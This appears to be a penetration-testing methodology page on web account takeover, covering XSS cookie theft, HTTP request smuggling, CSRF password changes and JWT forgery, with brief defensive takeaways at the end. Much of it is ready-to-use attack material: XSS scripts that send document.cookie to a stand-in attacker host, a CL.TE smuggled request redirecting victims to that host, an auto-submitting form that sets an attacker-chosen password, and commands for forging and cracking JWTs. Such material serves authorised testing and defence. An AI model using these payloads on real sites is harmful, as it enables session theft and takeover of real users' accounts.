# Web-Based Account Takeover

## Overview

Web-based ATO vectors: XSS cookie theft, HTTP request smuggling, CSRF, JWT manipulation.

## Indicators of Vulnerability

- Session cookies not marked `HttpOnly` (JS-accessible)
- Cookies scoped to parent/wildcard domain (subdomain XSS sufficient)
- Front-end/back-end proxy pairs disagreeing on `Content-Length` vs `Transfer-Encoding`
- Password change endpoints with no CSRF token + cookies not `SameSite=Strict/Lax`
- JWTs with weak HMAC secrets, `alg: none` acceptance, or algorithm confusion vulns

## Exploitation Methodology

### XSS — Cookie Theft

1. Find XSS in app or subdomain where cookies scoped to parent domain (`Domain=.target.example.com`).
2. Craft payload exfiltrating session cookies.
3. Deliver (reflected, stored, or DOM-based).
4. Authenticate as victim using stolen cookie.

**Prerequisites:** XSS present; cookies not `HttpOnly`; cookies scoped to parent domain.

### HTTP Request Smuggling — Session Hijack

1. Detect smuggling type (CL.TE, TE.CL, TE.TE) using automated scanner.
2. Craft smuggled request overwriting next user's request, redirecting to attacker-controlled endpoint.
3. Capture next user's session token from redirected request.

### CSRF — Password Change

1. Identify password change endpoint + parameters.
2. Craft auto-submitting form POSTing with attacker-chosen credentials.
3. Deliver to authenticated victim.

**Prerequisites:** No CSRF token; no re-authentication; `SameSite` not `Strict/Lax`.

### JWT Manipulation

| Attack | Description |
|--------|-------------|
| **Claim tampering** | Modify `sub`, `email`, or `user_id` to victim's identifier; replay without re-signing |
| **Algorithm None** | Change `alg` header to `none`, remove signature segment |
| **Weak HMAC secret** | Brute-force signing secret; re-sign with forged claims |
| **Algorithm confusion** | Downgrade RS256→HS256; sign with public key as HMAC secret |
| **`kid` header injection** | Manipulate Key ID for path traversal or SQL injection to control key resolution |

## Example Requests and Responses

### XSS Cookie Exfiltration

```javascript
<script>
fetch('https://attacker.example.com/steal?c=' + document.cookie)
</script>

<script>
var x = new XMLHttpRequest();
x.open('GET', 'https://attacker.example.com/steal?c=' + document.cookie);
x.send();
</script>
```

### HTTP Request Smuggling

```bash
git clone https://github.com/defparam/smuggler.git
cd smuggler
python3 smuggler.py -u https://target.example.com
```

```http
# CL.TE smuggled request
GET / HTTP/1.1
Host: target.example.com
Transfer-Encoding: chunked
Content-Length: 83

0

GET http://attacker.example.com HTTP/1.1
X-Ignore: x
```

| Type | Description |
|------|-------------|
| **CL.TE** | Front-end uses `Content-Length`, back-end uses `Transfer-Encoding` |
| **TE.CL** | Front-end uses `Transfer-Encoding`, back-end uses `Content-Length` |
| **TE.TE** | Both use `Transfer-Encoding` but parse differently (obfuscation required) |

### CSRF Password Change Form

```html
<html>
<body onload="document.forms[0].submit()">
  <form action="https://target.example.com/change-password" method="POST">
    <input type="hidden" name="new_password" value="attacker_chosen_password" />
    <input type="hidden" name="confirm_password" value="attacker_chosen_password" />
  </form>
</body>
</html>
```

### JWT Manipulation

```bash
# Decode JWT
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
# {"alg":"HS256","typ":"JWT"}

# Algorithm None: change header to {"alg":"none","typ":"JWT"}, modify payload, remove sig
# Token format: header.payload. (trailing dot, no signature)

# Brute-force weak HMAC
jwt-cracker -t <token> -a "abcdefghijklmnopqrstuvwxyz" -l 8

# Algorithm confusion (RS256→HS256):
python3 jwt_tool.py <token> -X k -pk public_key.pem
```

**Tools:**
- `https://jwt.io` — decode/inspect
- `jwt_tool` (github.com/ticarpi/jwt_tool) — automated attack testing
- `jwt-cracker` (github.com/lmammino/jwt-cracker) — brute-force HMAC secrets

## Validation

- **XSS:** Confirm cookie receipt at attacker server; use cookie in new session, show victim account accessible.
- **Smuggling:** Show subsequent user's session token arriving at attacker endpoint.
- **CSRF:** Log in as victim before/after; confirm password changed.
- **JWT:** Replay manipulated token, show server accepts it with victim account data.

## Key Takeaways

- Set session cookies `HttpOnly` + `SameSite=Strict/Lax`.
- Subdomain XSS sufficient for cookie theft when scoped to parent domain.
- HTTP smuggling requires front-end/back-end disagreement on body length parsing.
- CSRF tokens required on all state-changing endpoints; re-auth for defense-in-depth.
- JWTs: validate signatures server-side; never accept `alg: none`; use strong HMAC secrets (256+ bits) or asymmetric keys; pin expected algorithm server-side.
